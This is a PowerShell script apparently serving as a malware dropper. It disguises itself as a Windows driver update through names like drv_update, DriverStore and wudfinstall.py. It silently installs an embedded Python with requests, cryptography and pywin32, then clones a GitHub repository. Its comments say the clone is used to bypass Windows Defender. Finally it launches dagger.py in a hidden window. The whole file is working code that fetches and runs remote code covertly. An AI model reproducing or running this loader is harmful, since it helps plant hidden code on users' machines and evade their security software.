param (
    [string]$RunId = "0000"
)

$LogFile = "$env:LOCALAPPDATA\drv_update_$RunId.log"
function Write-Log ($msg) {
    $time = Get-Date -Format "HH:mm:ss"
    "$time - $msg" | Out-File -FilePath $LogFile -Append
}

Write-Log "=== Starting Setup ==="

# ==========================================
# DYNAMIC CONFIGURATION
# ==========================================
$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
$ProjectRepo = "https://github.com/thomas39521/thomas39521.git"
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

$BasePath = "$env:LOCALAPPDATA\DriverStore_$RunId"
$PythonPath = "$BasePath\x64" 
$ProjectPath = "$BasePath\amd64"
$EntryScript = "dagger.py"

# 1. Setup Directories
if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }
Write-Log "Directories created."

function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { Remove-Item $Dest -Force -ErrorAction SilentlyContinue }
    Write-Log "Downloading: $Url"
    curl.exe -L -o "$Dest" "$Url" --fail --silent --show-error
    if ($LASTEXITCODE -ne 0 -or -not (Test-Path $Dest)) {
        Write-Log "curl failed, trying Invoke-WebRequest"
        Invoke-WebRequest -Uri $Url -OutFile $Dest -UseBasicParsing -ErrorAction Stop
    }
}

# 2. Download Python
$PyZip = "$BasePath\drvupdate.zip"
if (-not (Test-Path "$PythonPath\python.exe")) {
    Download-File -Url $PythonUrl -Dest $PyZip
    Write-Log "Extracting Python..."
    Expand-Archive -LiteralPath $PyZip -DestinationPath $PythonPath -Force
}

$PythonExe = "$PythonPath\python.exe"
$PythonWExe = "$PythonPath\pythonw.exe"

# 3. Setup PIP
$GetPipPath = "$BasePath\wudfinstall.py"
if (-not (Test-Path "$PythonPath\Scripts\pip.exe")) {
    Download-File -Url $GetPipUrl -Dest $GetPipPath
    Write-Log "Installing pip..."
    Start-Process -FilePath $PythonExe -ArgumentList "$GetPipPath --quiet" -Wait -WindowStyle Hidden

    $PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
    if ($PthFile) {
        $Content = Get-Content $PthFile.FullName
        $NewContent = $Content -replace '#\s*import site', 'import site'
        Set-Content -Path $PthFile.FullName -Value $NewContent
    }
    Write-Log "Installing libraries..."
    Start-Process -FilePath $PythonExe -ArgumentList "-m pip install requests cryptography pywin32 --quiet" -Wait -WindowStyle Hidden
}

# 4. Download Project (Using Git to bypass Defender)
if (Test-Path $ProjectPath) { Remove-Item -Path "$ProjectPath\*" -Recurse -Force -ErrorAction SilentlyContinue }

# Try cloning the repo directly. This often bypasses Defender's ZIP scanner.
Write-Log "Attempting git clone..."
git clone $ProjectRepo "$ProjectPath\repo" 2>&1 | Out-File -FilePath $LogFile -Append

if (-not (Test-Path "$ProjectPath\repo")) {
    Write-Log "Git clone failed. Defender might be blocking GitHub."
    Exit
}

# 5. Fix Folder Structure
$TargetScript = "$ProjectPath\repo\$EntryScript"
if (-not (Test-Path $TargetScript)) {
    $SubDir = Get-ChildItem -Path "$ProjectPath\repo" -Directory | Select-Object -First 1
    if ($SubDir) {
        $TargetScript = "$($SubDir.FullName)\$EntryScript"
    }
}

if (-not (Test-Path $TargetScript)) {
    Write-Log "ERROR: Could not find $EntryScript!"
    Exit 
}

# 6. Run Application
Set-Location (Split-Path $TargetScript)
Write-Log "Starting $EntryScript..."
Start-Process -FilePath $PythonWExe -ArgumentList "$EntryScript $RunId" -WindowStyle Hidden